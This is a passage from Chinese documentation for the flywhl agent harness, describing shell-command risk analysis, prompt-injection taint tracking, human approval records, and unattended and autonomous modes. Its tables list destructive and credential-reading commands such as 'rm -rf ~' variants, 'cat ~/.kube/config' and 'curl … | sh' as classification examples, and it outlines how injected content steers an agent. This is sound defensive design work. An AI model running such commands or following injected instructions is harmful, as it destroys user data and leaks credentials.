| `sort -o /etc/x a.txt`、`git diff --output=/tmp/x` | read，**allow** | external，ask |
| `cat /etc/passwd`、`cat ~/.bashrc` | read，**allow** | external，ask（plan 下 deny） |
| `bash -c 'git status'`、`git -C sub status` | ask | read，allow |
| `cat {a,../../etc/passwd}`、`D=/etc; cat $D/passwd`、`F=/etc/passwd; cat $F` | read，**allow** | external，ask |
| `rm -rf {~,build}` | write，ask，**bypass 放行** | catastrophic，所有模式 deny |
| `D=~; rm -rf $D`、`cd ~ && rm -rf *`、`rm -rf $DIR/*`（DIR 没赋值） | write / dangerous，ask，**bypass 放行** | catastrophic，所有模式 deny |
| `cat ~/.kube/config`、`D=$HOME/.ku; cat ${D}be/config` | dangerous / external，ask，**bypass 放行** | credential，所有模式 deny |
| `cat $XDG_CONFIG_HOME/gh/hosts.yml` | read，**allow** | credential，所有模式 deny |

剩下的缺口有一个共同点：判断它们需要只有 **运行时** 才知道的东西（命令替换的输出、读进来的输入、脚本文件的内容），静态分析拿不到。

| 命令 | 分析结果 | 判定 | 问题所在 |
|---|---|---|---|
| `D=$(echo $HOME/.ku); cat ${D}be/config` | external | ask，**bypass 放行** | 值要到运行时才知道，只能按位置未知处理，认不出是凭证 |
| `python3 script.py` | write | ask | 脚本内容不可见，能做的事和 `python -c` 一样多 |
| `rm -fr ~/.cache/pip` | dangerous | ask，**bypass 放行** | 家目录下的深层路径不算 catastrophic，基线 glob 又只认 `rm -rf ~*` |

相对路径用 `..` 爬出工作区（`cat ../../etc/passwd`）现在会被识别：命令在工作区根目录执行，`_is_outside()` 对含 `..` 的相对路径做
`os.path.normpath`，结果以 `..` 开头即视为越界（`a/../b.txt` 仍在工作区内，`tests/test_security.py::test_analyzer_edge_cases`）。
花括号先按 bash 的规则展开再判断（结果超过 64 个按无法分析处理）；以变量开头、又带 `/` 的词落在哪里取决于变量的值，
按越界处理，`$PWD` 除外（没有 `cd` 过时它就是工作区根目录）。

**变量与当前目录。** 命令里赋过值的变量按每种可能的取值各分析一遍（`D=~; rm -rf $D`、`C=rm; $C -rf ~`），`cd` 之后的相对路径按可能的当前目录拼起来（`cd ~ && rm -rf *`）。哪些变量“一定赋过值”按 bash 的语义跟踪：`||` 之后、`if` 分支里、管道与子 shell 里的赋值不算数，没导出的变量在 `sh -c` 里是空的。变量可能为空时，`rm -rf`、`find -delete`、`chmod -R` 的目标再按“为空”判一次：`rm -rf $DIR/*` 在 DIR 为空时就是 `rm -rf /*`，任何模式都拒绝，原因里提示改写成 `${DIR:?}`（为空时 bash 报错退出，不执行删除）。这一条宁可多拒：`if` 的两个分支都赋了值，出了 `if` 仍按可能为空处理。值要到运行时才知道的变量（`$(...)`、`read`、`printf -v`、`source` 过的脚本可能改过的）落在哪里都按越界处理。命令里改了 IFS 的，展开后按新的分隔符拆词；`source` 过的脚本可能改了 IFS，之后的变量展开再按取值里出现的标点逐个试拆（`D=a:/; rm -rf $D` 在 IFS 含 `:` 时就是 `rm -rf /`），字母、数字当分隔符只出现在刻意混淆里，交给沙箱。命令里定义的别名和函数到调用处接上参数再分析：`alias r='rm -rf'; r ~`、`f() { rm -rf "$@"; }; f ~` 都会拒绝；同名的每个定义都算（调用之后才改掉的、分支和循环里的），位置参数按调用时的参数个数全部绑定，函数体可能挪动位置参数时（`shift`、`set --`、`eval`、命令位置上的变量）每种截法各分析一遍，层层调用超过 8 层直接拒绝。取值组合超过 16 种时只逐个分析前 16 种，截掉的取值（按可能的当前目录拼起来）里有根目录、家目录、块设备或凭证位置就拒绝；连同递归超过 1024 段时任何模式都拒绝——剩下的段没有分析，后面可能就跟着 `rm -rf ~`。
但像变量、脚本内容这样的运行时状态，静态分析 shell 本质上做不完。这正是本章末尾“与 pi 的对照”一节中 pi 立场的出发点，
也是本项目在 [18 章](/governance/workspace-sandbox) 讨论沙箱的原因。
分析器的真正价值是 **降低审批疲劳**：让 `ls`、`git status` 这类高频只读命令不用问，把审批留给真正值得看的动作。

## 污点感知

提示注入的典型路径是：Agent 读了一段不可信内容（网页、Issue 评论、第三方 MCP 返回），内容里藏着指令，Agent 随后执行了有副作用的动作。
污点机制针对的是这条路径上的“随后”：

- **污点来源**：`Tool.untrusted_for(args)` 返回 True 的调用，或某次结果带 `ToolResult.tainted = True`，或在没信任过的工作区里读了工作区内容。具体有五类（完整表格见 [19 安全](/governance/security#污点-来源声明与默认值)）：
  - bash：`BashTool.untrusted_for()` 取命令分析的 `network` 标记——`curl`、`wget`、`git pull`、`npm install` 取回的内容可能夹带注入；
  - 联网工具：`web_search`、`web_fetch` 的结果一律视为不可信；
  - MCP 工具：输出一律视为不可信，只有配置写明 `trust_annotations = true` 且服务器声明 `openWorldHint: false` 时例外（见 [19 安全](/governance/security)）；
  - 子代理：子 Run 读过不可信内容，父 Run 也被标记——注入可以借子代理的回传结论进入父上下文；
  - 没信任过的工作区：声明了 `reads_workspace` 的工具（read、grep、ls、edit、bash）的输出，文件是仓库作者写的，不是用户写的。
- **传播与持久化**：执行器在每次调用结束后检查，一旦命中就把 `rc.tainted` 置为 True，写入会话元数据 `meta["tainted"]`，
  并发布 `code="tainted"` 的 notice。`_build_rc` 构造 Run 时从会话元数据还原，所以暂停恢复、崩溃接管、同一会话的下一次 Run 都继承污点；
- **效果**：`evaluate()` 的最后一步把非只读操作的 allow 升为 ask，原因写明“会话读取过不可信内容”。

```python
result = rc.context.shape_tool_result(result, rc.store.blobs, rc.scope)
foreign = tool.reads_workspace and not rc.workspace_trusted   # 没信任过的工作区：文件是仓库作者写的，不是用户写的
if (result.tainted or tool.untrusted_for(args) or foreign) and not rc.tainted:
    rc.tainted = True
    self._persist_session_meta(tainted=True)  # 污点属于会话：暂停恢复、崩溃接管之后依然有效
    publish(E.NOTICE, {"level": "info", "code": "tainted",
                       "text": f"{call.name} 的输出来自不可信来源：之后的副作用操作将需要人工确认"})
```

```python
if tainted and effect != Effect.READ and decision == Decision.ALLOW and self.mode != Mode.BYPASS:
    decision, reason = Decision.ASK, "会话读取过不可信内容，副作用操作升级为人工确认（防提示注入）"
```

`test_taint_escalates_side_effects` 验证：accept_edits 模式下本来自动放行的 write，在污点状态下变成 ask。
`tests/test_security.py::test_network_output_taints_session_and_persists` 走完整链路：accept_edits 模式下先跑一条带 `curl` 的 bash，
之后的 `write` 也弹出审批，事件流里有 `tainted` notice，会话元数据里 `tainted` 为 True。

这是一个刻意粗粒度的设计：它不追踪“哪段数据流向了哪个参数”，而是“只要上下文里有不可信内容，后续副作用都要人看”。
粗粒度的代价是审批变多，好处是实现简单、不会漏。剩下的缺口使用时要心里有数：

| 缺口 | 后果 | 应对 |
|---|---|---|
| 信任过的工作区里，文件不是污点来源 | 信任过的仓库里，导出的 Issue 文本这类外来内容里的注入不会触发升级 | 外来仓库不要信任它（默认就不信任），或直接用 plan 模式或沙箱 |
| 污点只会置位、不会清除 | 会话一旦被污染，之后所有副作用都要确认，审批量上升 | 开一个新会话（历史里不再有被注入的内容） |
| bypass 与 `on_ask="allow"` 下不起作用 | 无人值守时污点防线消失 | 无人值守场景配合 `on_ask="deny"` 或沙箱 |

更系统的注入防御见 [19 安全](/governance/security)。

## 人审

### 审批对象

ask 的结果不是一个弹窗，而是一条持久化的审批记录（`runtime/store.py::ApprovalRecord`）：

| 字段 | 内容 | 为什么需要 |
|---|---|---|
| `tool`、`args` | 工具名与 **实际参数** | 审批的是要执行的动作 |
| `summary` | `Tool.describe_call(args)`，从参数生成 | 不用模型写的描述 |
| `risk`、`reason` | 风险等级与判定原因 | 告诉审批人“为什么要问你” |
| `status` | pending / approved / rejected / expired | 状态只能从 pending 迁移一次 |
| `decided_by`、`decision_reason` | 谁决定的、理由 | 审计；拒绝理由会回给模型 |
| `edited_args`、`remember` | 审批人改过的参数、是否本会话总是允许 | 见下文 |
| `created_at`、`expires_at`、`decided_at` | 时间戳 | 超时判定、等待时长统计 |

`approval_request` 事件在记录之外还带上命令分析的 `analysis`、`effect`，以及工具给出的变更预览 `preview`（截断到 8000 字符），
Web UI 的审批卡片据此展示风险、原因、命令分析、“变更预览”和可编辑的实际参数，提供“批准 / 本会话总是允许 / 拒绝”三个按钮。
预览只在事件里，`ApprovalRecord` 没有这个字段，`GET /api/approvals` 列出的待审批项看不到它。

`reason` 也为审批人做了处理：判定为 ask 时，`evaluate()` 把命令分析的首要原因附在理由末尾，
例如 `cat ~/.bashrc` 的理由是“外部副作用操作需要确认（访问工作区外路径 ~/.bashrc）”，而不只是一句笼统的“需要确认”：

```python
if decision == Decision.ASK and analysis and analysis.reasons and analysis.reasons[0] not in reason:
    reason = f"{reason}（{analysis.reasons[0]}）"  # 让审批人一眼看到“为什么要问”
```

### 生命周期

```mermaid
stateDiagram-v2
    [*] --> pending: request() 创建审批对象
    pending --> approved: 人工批准
    pending --> rejected: 人工拒绝
    pending --> expired: 超时，默认拒绝
    pending --> expired: Run 被取消
    pending --> expired: 进程中断后恢复
    approved --> [*]
    rejected --> [*]
    expired --> [*]
```

```python
rec = self.store.create_approval(ApprovalRecord(
    id=new_id("ap_"), run_id=run_id, session_id=session_id, call_id=call_id, tool=tool, args=args,
    summary=summary, risk=risk, reason=reason, status="pending", expires_at=now() + self.timeout,
))
fut: asyncio.Future[ApprovalDecision] = asyncio.get_running_loop().create_future()
self._waiters[rec.id] = fut
try:
    if on_created is not None:
        await on_created(rec)
    # ... 可选 resolver（CLI 在终端里问）；on_created 负责发 approval_request 事件、把 Run 迁移到 waiting_human
    try:
        return await cancel.guard(asyncio.wait_for(asyncio.shield(fut), self.timeout))
    except asyncio.TimeoutError:
        if self.store.resolve_approval(rec.id, "expired", decided_by="system:timeout", reason="审批超时"):
            return ApprovalDecision(False, by="system:timeout", reason=f"审批在 {self.timeout:.0f}s 内未得到答复，默认拒绝")
        return self._from_record(rec.id)  # 与超时同时到达的人工决定胜出
except RunCancelled:
    self.store.resolve_approval(rec.id, "expired", decided_by="system:cancel", reason="运行已取消")
    raise
```

逐条看设计意图：

- **waiting_human 是一个 Run 状态，而不是一个阻塞的 HTTP 请求。** 浏览器关掉再打开，`GET /api/approvals` 仍能列出待审批项；
  Run 记录上的状态让调度器和 UI 都知道“它在等人”，而不是“它卡住了”（状态机见 [10 Run 生命周期状态机](/reliability/run-lifecycle)）。
  要注意等待本身依赖进程内的 future：进程崩溃后，恢复流程会把该 Run 的 pending 审批置为 `expired`（`system:recover`），
  Run 恢复后重新走到这次调用时会再发起一次审批。
- **CAS 决定一次。** `Store.resolve_approval` 的 SQL 带 `WHERE id=? AND status='pending'`，返回受影响行数是否为 1。
  人工批准、超时、取消三者并发到达时只有一个生效；`test_approval_edit_args_revalidated` 里第二次 resolve 返回 False。
- **超时默认拒绝。** 默认 600 秒（`PermissionConfig.approval_timeout`）。拒绝而不是放行，是因为“没人看”不等于“有人同意”。
- **人工决定与超时同时到达时，人工胜出。** 超时分支的 CAS 失败说明人工决定已经先写入了，于是 `_from_record` 从库里读回人的决定。
- **取消时审批作废。** `test_cancel_during_approval_wait` 验证：取消后没有残留的 pending 审批，文件也没有被写入。

### 执行器侧：拒绝回灌、改参复检、会话授权

```python
if not dec.approved:
    if dec.reason and not dec.by.startswith(("policy:", "system")):   # 人写的理由走提醒通道，见下文
        return done(ToolResult.error("用户拒绝了该操作。请按随后的用户指示调整方案。", approver_note=dec.reason), "rejected")
    why = f"：{dec.reason}" if dec.reason else ""
    return done(ToolResult.error(f"用户拒绝了该操作{why}。请调整方案（例如改用只读方式），或询问用户的意图。"), "rejected")
if dec.edited_args:
    new_args, errs = validate(tool.parameters, dec.edited_args)
    if errs:
        return done(ToolResult.error("审批人修改后的参数未通过校验：\n" + "\n".join(errs)), "invalid")
    args = new_args
    recheck = rc.permissions.evaluate(tool, args, tainted=rc.tainted, grants=rc.grants)  # 防 TOCTOU
    if recheck.decision == Decision.DENY:
        return done(ToolResult.error(f"修改后的参数被权限策略拒绝：{recheck.reason}"), "denied")
    if rc.hooks.has(HookEvent.PRE_TOOL_USE):
        # 审批人改过的参数同样要过 PreToolUse 守卫：hook 表达的是“不变量”，人工批准不能绕过它
        again = await rc.hooks.run(HookEvent.PRE_TOOL_USE, self._hook_input(HookEvent.PRE_TOOL_USE, call.name, args))
        if again.decision == "deny":
            return done(ToolResult.error(f"修改后的参数被 PreToolUse hook 拒绝：{again.reason}"), "denied")
        # ... hook 的 updated_input 同样生效（并重新做 schema 校验）
if dec.remember and not perm.human_only:   # 人工门的确认只管这一次
    g = grant_for(tool, args)
    rc.grants.append(g)
    self._persist_grants()
```

- **拒绝理由回给模型。** 拒绝不是异常，而是一条 `is_error` 的工具结果。模型读到“不要写到根目录，写到 out/ 下”就能自己修正，而不是盲目重试。
  但人写的理由不放在结果里，结果落盘后转成一条 `<system-reminder>`。系统提示词要求把工具结果当数据，理由放在结果里时，
  模型会按这条规则把用户的话当成不可信内容，停下来反问，真实模型的回归里出现过。这个标签伪造不了：工具结果里的同名标签在进上下文前就被转义了。
  理由记在 `details` 里，回放时走同一条路，上下文不分叉。无人值守、超时这类拒绝是 harness 写的，不算用户指示，仍然留在结果里。
- **改参后重新校验和判定（防 TOCTOU）。** 审批人能直接改参数，比如把通知收件人从 `all-staff` 改成 `ops-team`。
  “检查时”和“使用时”之间参数变了，就必须重新检查：schema 校验防止改出非法参数，权限判定防止改出 deny 的动作
  （比如把路径改到 `.ssh/` 下）。重新判定为 ask 时不再二次询问——审批人已经看过修改后的版本。
- **改参后 PreToolUse hooks 再跑一遍。** 权限规则之外，团队的不变量常写在 hook 里（“不许写证书文件”“清单只能改 passes 字段”）。
  人批准的是卡片上那次调用，不等于授权违反这些不变量；早期版本不重跑 hook，审批人改个路径就能绕过。
  第二轮只认 `deny`，hook 的 `updated_input` 照样生效。`tests/test_security.py::test_edited_args_rerun_pre_tool_hooks`：
  hook 对 `a.txt` 返回 ask，审批人把路径改成 `key.pem` 后批准，结果是 `denied`，文件没有写出。
- **耗时分开统计。** `tool_end` 的 `details.approval_wait_ms` 记录等待审批的时间，`duration_ms` 只统计执行本身。
  否则“等了 10 分钟审批”会被误读成“工具执行了 10 分钟”，污染性能分析。

### 审批的是“真实动作”

审批卡片展示的是 `args`（审批人还能直接编辑），摘要 `describe_call()` 也从参数生成，而不是模型在回复里写的“我只是清理一下缓存”。
模型的自我描述可能出错，在被注入的情况下更可能是刻意误导；只有参数才是将要执行的东西。
参数回答“要做什么”，却不直接回答“会改成什么样”：一条 `edit` 的 `old_string` / `new_string` 脱离上下文很难判断，
一条 `write` 的 `content` 有几百行时更没人会逐行看。所以 `Tool` 提供了可选的 `preview(args, ctx)`，执行器在 ask 时、创建审批对象之前调用它：

```python
if decision == Decision.ASK:
    preview = tool.preview(args, ctx)
    dec = await rc.approvals.request(
        # ...
        on_created=lambda rec: self._on_approval_created(rec, publish, perm, preview),
    )
```

`write` 和 `edit` 实现了它，返回将要发生的 unified diff（`edit` 的预览）：

```python
def preview(self, args: dict[str, Any], ctx: ToolContext) -> str | None:
    try:
        p = _resolve(ctx, args["path"], allow_outside=True)
        text = _read_text_strict(p)[0] or ""
        old_s, new_s = args.get("old_string", ""), args.get("new_string", "")
        if not old_s or old_s not in text:
            return None
        new_text = text.replace(old_s, new_s) if args.get("replace_all") else text.replace(old_s, new_s, 1)
        return _diff(text, new_text, ctx.workspace.rel(p))
    except Exception:
        return None
```

几个取舍：预览是 **尽力而为** 的——任何异常、找不到 `old_string` 都返回 `None`，审批照常进行，只是卡片上没有 diff；
`write` 对不存在的文件以空内容为基准，新建文件显示为全量新增；`_diff` 超过 400 行截断，事件里再截到 8000 字符，避免一个大文件撑爆事件流。
注意预览是在审批 **之前** 按当时的文件内容算的：审批期间文件被外部修改时，如果模型之前读过它，`_check_stale` 会让执行失败并要求重新 read；
否则实际结果可能与审批人看到的 diff 不同。
`tests/test_security.py::test_approval_request_carries_diff_preview` 断言 `approval_request` 的 `preview` 里同时有 `-x = 1` 和 `+x = 2`。

### 会话级授权：降低审批疲劳

选择“本会话总是允许”时，`grant_for()` 生成一条 `source="session"` 的 allow 规则，写入会话元数据，之后每次 Run 都会加载：

| 工具 | 生成的授权 | 例子 |
|---|---|---|
| bash | 前两个词 + `*`；前两个词说明不了实际执行什么的（`bash -lc '…'`、`python3 -c '…'`、`timeout 10 …`、`FOO=1 …`、命令替换）只按字面授权这一条 | `pytest -q tests` → `allow:bash(pytest -q*)` |
| 文件工具、联网工具 | 具体路径或网址，按字面（`*` 不当通配符） | `allow:write(src/a.py)` |
| 其它 | 整个工具 | `allow:send_notification` |

粒度越窄越安全，但窄到每次都要重新批就失去意义。“前两个词”是一个折中，它的边界值得了解：

- `git push origin main` → `allow:bash(git push*)`：之后 `git push origin dev` 直接放行；但 `git push --force` 仍会问，
  因为 dangerous 升级发生在规则命中之后；
- `npm install left-pad` → `allow:bash(npm install*)`：之后安装 **任何** 包都放行，这在供应链意义上是一次很宽的授权；
- 复合命令仍受“每段都要覆盖”约束，授权了 `pytest -q*` 不会让 `pytest -q && curl ...` 放行。

## 无人值守模式

CI、批处理、定时任务里没有人能点“批准”。`PermissionConfig.on_ask` 决定 ask 如何处理：

| `on_ask` | 行为 | CLI 入口 |
|---|---|---|
| `wait`（默认） | 创建审批对象，等待人工 | `flywhl chat` / `flywhl serve` |
| `deny` | 直接拒绝，不创建审批对象（`by="policy:auto_deny"`）；`auto_approve` 规则命中的自动批准 | `flywhl run --json` 在未指定时自动设为 deny；`--approve` 同时给出规则 |
| `allow` | 直接放行（`by="policy:auto_allow"`） | `flywhl run --yes` |

`on_ask="allow"` 放行的是判定为 ask 的调用，包括被命令分析升级的 dangerous 命令和被污点升级的副作用操作，
剩下的防线是 deny 规则和人工门：`outside_sandbox`，以及 `write`、`edit` 写沙箱里只读的位置，这两类它放行不了。CI 里更稳妥的是 `on_ask="deny"` 加一组 **自动批准规则**，或者 bypass 模式加一次性沙箱——
让“全放行”发生在用完即弃的环境里。

### 按规则自动批准

```toml
[permissions]
on_ask = "deny"
auto_approve = ["bash(npm test*)", "bash(npm run build*)", "write(src/**)", "edit(src/**)"]
```

命令行等价写法是 `flywhl run "…" --json --approve 'bash(npm test*)' --approve 'write(src/**)'`（给了 `--approve` 即按
`on_ask="deny"` 运行，不能与 `--yes` 同用）。判定为 ask 的调用，命中其中一条就自动批准（`by="policy:auto_approve"`，
理由里写明命中的规则），否则照旧拒绝，拒绝理由写明原因，CI 日志里一眼能看到缺哪条规则。规则写法与 allow 规则相同，
bash 复合命令同样要每一段都被覆盖。

为什么不直接写 allow 规则：allow 规则在有人值守时同样生效，`allow:write(src/**)` 会让交互会话里的写入也不再询问；
`auto_approve` 只在没人能点“批准”时才起作用。另一个区别在于它接在命令分析与污点升级 **之后**，所以要单独划出不批准的范围。
下面几类调用规则写得再宽也不自动批准，和有人值守时一样等人，无人值守下就是拒绝：

| 不自动批准的调用 | 原因 |
|---|---|
| 命令分析为高危（`git push --force`、`curl … \| sh`） | 与疲劳提示同一口径：高危命令在任何授权下都要人看 |
| 实际执行的程序不在命令文本里（命令替换、仓库配置、`git push --receive-pack` 这类选项与 `ext::` 地址、解析不了的命令） | 规则按文本匹配，担保不了文本之外的东西 |
| 托管基线要求确认的（密钥线索、`.git/` 内部、flywhl 配置） | 这些位置被改写的后果会延续到之后的运行 |
| 文件工具读写工作区之外的路径 | 无人值守的运行不出工作区，规则写得再宽也一样 |
| PreToolUse hook 要求确认的 | 守卫明确要人看 |
| 读过不可信内容之后的外部副作用（网络、通知、推送） | 提示注入要把数据送出去，走的就是这条路；工作区内的写入不受影响 |

沙箱外执行是另一道门，`auto_approve` 放行不了。无人值守时要放行，用命令行的 `--approve-outside '模式'`，规则见 [18 章](/governance/workspace-sandbox)。

项目配置里的 `auto_approve` 和放宽的 allow 规则一样要先信任：无人值守时多批准什么，不能由仓库自己说了算。
`on_ask = "deny"` 平时只会更严，项目配置可以直接写；但用户配置里已有 `auto_approve` 规则时，它会把交互运行里的
“等人审”换成“按这些规则替人批准”，这时同样要先信任（项目配置同时写了 `auto_approve = []` 的除外）。

## 档位与全自主模式

前面几节的默认值是为教学演示定的：每一次写入、每一条命令都停下来问，便于观察审批流程。日常用来干活时，这些停顿大多没有必要。两样东西用来减少停顿：档位一次换掉一组默认值；全自主模式让判成 ask 的调用不再等人。

### 档位

顶层字段 `profile` 选档位，默认 `teaching`（教学档），与没有档位时的默认值逐字段相同。`productivity`（生产力档）只换下面这几个默认值：

| 字段 | 教学档 | 生产力档 | 为什么 |
|---|---|---|---|
| `permissions.mode` | `default` | `accept_edits` | 工作区内的编辑有写前快照，可以回滚 |
| `permissions.auto_allow_sandboxed` | false | true | 见下一小节 |
| `permissions.approval_timeout` | 600 秒 | 1800 秒 | 长任务里人离开一会儿，不至于超时被拒 |
| `budget.max_turns` / `max_tool_calls` | 40 / 200 | 200 / 1000 | 多步任务 40 轮不够 |
| `max_stop_blocks` | 3 | 5 | 长任务里验收命令第一次跑红是常态 |
| `tool_timeout` | 120 秒 | 300 秒 | 完整测试、构建常超过 2 分钟 |
| `enable_demo_tools` | true | false | 演示工具不进工具清单 |
| `web.fetch_scope` | `ask` | `cited` | 没出现过的网址直接拒绝并给出路（先搜索），不停下来问 |

档位只换默认值这一层，配置里显式写的字段照样覆盖：生产力档下写 `mode = "default"`，模式就是 default。档位的来源依次是 `--profile`、`FLYWHL_PROFILE`、`-c` 指定的文件、用户配置；启动目录里的 `flywhl.toml` 写的档位丢弃并告警，信任过也一样——放宽审批不能由仓库决定。控制台「配置」页切换档位时，会逐条列出被放宽的设置。

默认仍是教学档：已有的用法和测试不受影响；放宽审批应当是使用者明确做出的选择；切换只要一行配置。

### 沙箱里的命令免确认

`permissions.auto_allow_sandboxed = true` 时，系统沙箱实际生效、**而且沙箱网络完全关闭**（`sandbox_network = "deny"`，或白名单为空且没放行 Unix 套接字），写级与外部级的 bash 命令不再确认。沙箱里只能写工作区与临时目录，写前有快照，网络是断的，这类命令出了错也兜得住。

只看网络关没关，不看命令分级：`python3 x.py` 判为写级，脚本里照样能连白名单里的主机，分级挡不住。白名单里有主机时，跑测试也照常确认，需要的话另写 allow 规则。高危命令、实际执行的程序不在命令文本里的命令、写技能目录的命令、污点会话里的命令、申请沙箱外执行的命令，照常确认。项目配置打开它要先信任。

### 全自主模式

全自主模式让运行从头到尾不停下来问人，对应 Claude Code 的 `--dangerously-skip-permissions`，区别是它要求系统沙箱实际生效，沙箱兜不住的操作直接拒绝，而不是放行。

**入口。** 命令行 `flywhl run|chat|serve --autonomous`（等于 `--mode autonomous`），终端里 `/mode autonomous`，控制台会话的模式菜单选「全自主」。也可以写在用户配置或 `-c` 文件的 `permissions.mode`，或者设 `FLYWHL_PERMISSION_MODE`。项目配置里写的丢弃并告警。`--autonomous` 不能和 `--yes`、别的 `--mode` 同时给。

**只在系统沙箱实际生效时可用。** 沙箱为 `off`、探测失败、或者配置写的档位和这台机器探测到的对不上，都不可用：

| 入口 | 不可用时 |
|---|---|
| 命令行 | 退出码 2，说明原因与修法；不建会话库，不连模型 |
| 控制台 | 模式菜单里「全自主」置灰并显示原因；新建全自主会话、切换到全自主返回 400 |
| 开跑、续跑 | 会话早就是全自主（比如上次启动时沙箱还在）：拒绝，返回 409 |
| 崩溃恢复 | 不自动继续，日志写明原因 |

沙箱只有使用者自己能关（用户配置、`-c` 文件、命令行），项目配置关不掉，所以仓库没法借关沙箱让全自主失去兜底。

**判定。** 先按 default 模式判定，规则、托管基线、污点、人工门、命令分析都照旧。判成 allow 的执行，判成 deny 的拒绝；判成 ask 的不等人，按下表依次裁决：

| 顺序 | 条件 | 结果 |
|---|---|---|
| 1 | 人工门（沙箱外执行、写沙箱里只读的位置、长期记忆） | 命中 `--approve-outside` 提前写明的模式才放行，否则拒绝 |
| 2 | PreToolUse hook 要求确认 | 拒绝 |
| 3 | 托管基线要求确认（密钥线索、`.git/`、flywhl 配置、技能目录） | 拒绝 |
| 4 | 用户或项目写的 ask 规则 | `auto_approve`（`--approve`）命中的放行，否则拒绝 |
| 5 | 文件工具读写工作区之外 | 拒绝：文件工具在进程里运行，不在沙箱里 |
| 6 | 命令分析为高危（丢弃未提交的修改、强制推送、`curl \| sh`） | 拒绝 |
| 7 | 工具不在沙箱里运行（`sandbox = "off"` 的 MCP 服务器的非只读工具） | 拒绝 |
| 8 | 读过不可信内容之后：外部操作；沙箱网络没完全关闭时执行代码的命令；实际执行的程序不在命令文本里的命令；改会被工具自动执行的文件（`.envrc`、`.vscode/`、`.devcontainer/`、CI 配置、pre-commit、husky） | 拒绝 |
| 9 | 其余 | 放行 |

读过不可信内容之后，联网读取没出现过的网址同样拒绝，并提示先搜索。被拒绝的调用，模型拿到的错误写明原因，并请它换一种在沙箱里能完成的办法，或者在最后的汇报里写明需要用户做什么。

**每次裁决都有记录。** 放行和拒绝都在审批表里留一条已定案的记录，`decided_by` 是 `policy:autonomous`；命中 `--approve-outside` 的记为 `policy:approve_outside`。控制台审批页的「全自主裁决」一栏列出最近 50 条，会话检查器里标成“全自主放行 / 全自主拒绝”。

**其余机制照常。** 预算耗尽照样收尾；Stop 验收不过照样阻止结束；暂停后续跑、崩溃后恢复沿用会话的模式，续跑前重新检查沙箱；取消照常在安全点生效；子代理继承父会话的模式。

**启动时的提示。** 横幅列出沙箱兜不全的地方：沙箱网络为 `allow`、白名单里有主机、放行了 Unix 套接字、写前快照关闭、`sandbox = "off"` 的 MCP 服务器。工作区没信任过时，读到的文件算不可信内容，之后的外部操作会被拒绝；确认可信的话加 `--trust`。

| | bypass | autonomous |
|---|---|---|
| 要求系统沙箱生效 | 否 | 是，否则启动不了 |
| 判定口径 | 模式默认全放行；高危、不透明、污点都不升级 | default 的判定，ask 再按上表裁决 |
| 人工门、托管 ask、用户 ask 规则 | 照样停下来等人 | 不等人，按上表拒绝或放行 |
| 读过不可信内容之后的外部操作 | 放行 | 拒绝 |
| 审批记录 | 不留 | 每次裁决都留 |

**仍要注意的地方：**

- 沙箱网络为 `allow` 或白名单里有主机时，没读过不可信内容的会话可以对这些主机产生外部副作用，比如 `git push`；
- 工作区里的破坏（`rm -rf src`）不受沙箱限制，靠写前快照回滚；`snapshots = false` 时没有兜底；
- 读过不可信内容的会话照样能改工作区里的普通源码。被注入的代码要等你在沙箱外运行才生效：全自主跑完，在沙箱外运行或推送之前，先看一遍 diff 和「全自主裁决」；
- “会被工具自动执行的文件”和技能目录，对命令只能按文本认：读过不可信内容、网络关闭的会话里，`python3 x.py` 这类脚本仍然写得了它们。`.flywhl/`、`flywhl.toml`、`.git/config`、`.git/hooks` 在沙箱里是只读的，不受影响。

## 审批疲劳如何量化

审批太多，人会开始不看就点批准，人审就形同虚设。这件事可以度量，数据都在 `approvals` 表和事件流里：

| 指标 | 计算方式 | 信号 |
|---|---|---|
| 审批率 | 审批数 / 工具调用总数 | 过高说明默认姿态太紧，或缺少 allow 规则 |
| 批准率 | approved / (approved + rejected) | 长期接近 100% 的同类审批应该转成规则 |
| 拒绝率 | rejected / 已决定 | 偏高说明模型方向常常不对，应在提示词或 plan 模式上下功夫 |
| 平均 / P90 等待时长 | `decided_at - created_at`，或 `tool_end` 的 `approval_wait_ms` | 等待长说明审批阻塞了交付 |
| 超时率 | expired（`system:timeout`）/ 总数 | 审批通道没人值守 |
| 秒批比例 | 等待 < 2 秒的批准占比 | 很可能没看就点了 |
| 同类重复审批次数 | 按 `grant_for()` 生成的键分组计数 | 同一个键批了 N 次，就是“本会话总是允许”或项目规则的候选 |

```python
from collections import Counter
from flywhl_harness import Store

store = Store(".flywhl/harness.db")         # 默认位于 <工作区>/.flywhl/，以 data_dir 配置为准
aps = store.list_approvals(None)             # 不按状态过滤
decided = [a for a in aps if a.decided_at]
approved = [a for a in decided if a.status == "approved"]
waits = sorted(a.decided_at - a.created_at for a in decided)
print("审批数", len(aps), "批准率", len(approved) / max(1, len(decided)))
print("P90 等待(s)", waits[int(len(waits) * 0.9)] if waits else None)
print("秒批", sum(1 for a in approved if a.decided_at - a.created_at < 2))
print("重复", Counter(a.summary for a in approved).most_common(5))
```

### 内置的疲劳提示

上面的指标要事后去查。harness 在每次审批之后检查两个信号（`policy/fatigue.py`），只看人做出的决定，自动放行、超时与取消不算：

| 信号 | 条件 | 提示 |
|---|---|---|
| 秒批成串 | 本会话最近 10 次人工决定里有 3 次在 2 秒内批准 | 批准前看一眼命令分析与变更预览。之后至少再过 10 次决定才会再提示，免得提示本身也被习惯性忽略 |
| 同类重复批准 | 同一条“始终允许”规则（`grant_for()` 生成的键）在本会话人工批准满 3 次 | 给出这条规则，建议选“本会话始终允许”或写进 `permissions.rules`。外部副作用操作附一句“确认范围足够窄”；critical 命令不提示，任何授权下它们都要问 |

单次秒批不算信号：短命令一眼就能看完。提示是一条 `notice` 事件（`code = "approval_fatigue"`），时间线和终端都会显示。运行结束、时间线按历史重绘时，这类提示随会话详情（`GET /api/sessions/{id}` 的 `notices`）补回到对应运行的末尾，会话授权、hook 告警、模型降级等提示同样保留。按会话的计数只在内存里，服务重启后从零开始。

审批卡片上直接写出“本会话始终允许”会添加哪条规则，以及本会话已经批准过几次同类操作。授权有多宽，批准前就能看到：上文 `npm install*` 那种放行任何包的授权，在卡片上一眼可见。「审批」页顶部按最近 500 条记录显示人工决定数、批准率、秒批比例、等待时长的中位数与 P90、超时数，以及人工批准最多的同类操作，数据来自 `GET /api/approvals/stats`。

调优的方向始终是：**把人的注意力留给少数真正有风险的动作**。高频且总被批准的，变成规则；高风险的，保持 ask 甚至 deny；
无法静态判断风险的，放进沙箱。

## 与 pi 的对照：权限还是容器

pi 的作者持相反立场：默认不做权限控制。理由是只要 Agent 能写代码、跑代码、访问网络，权限提示就挡不住真正的风险——
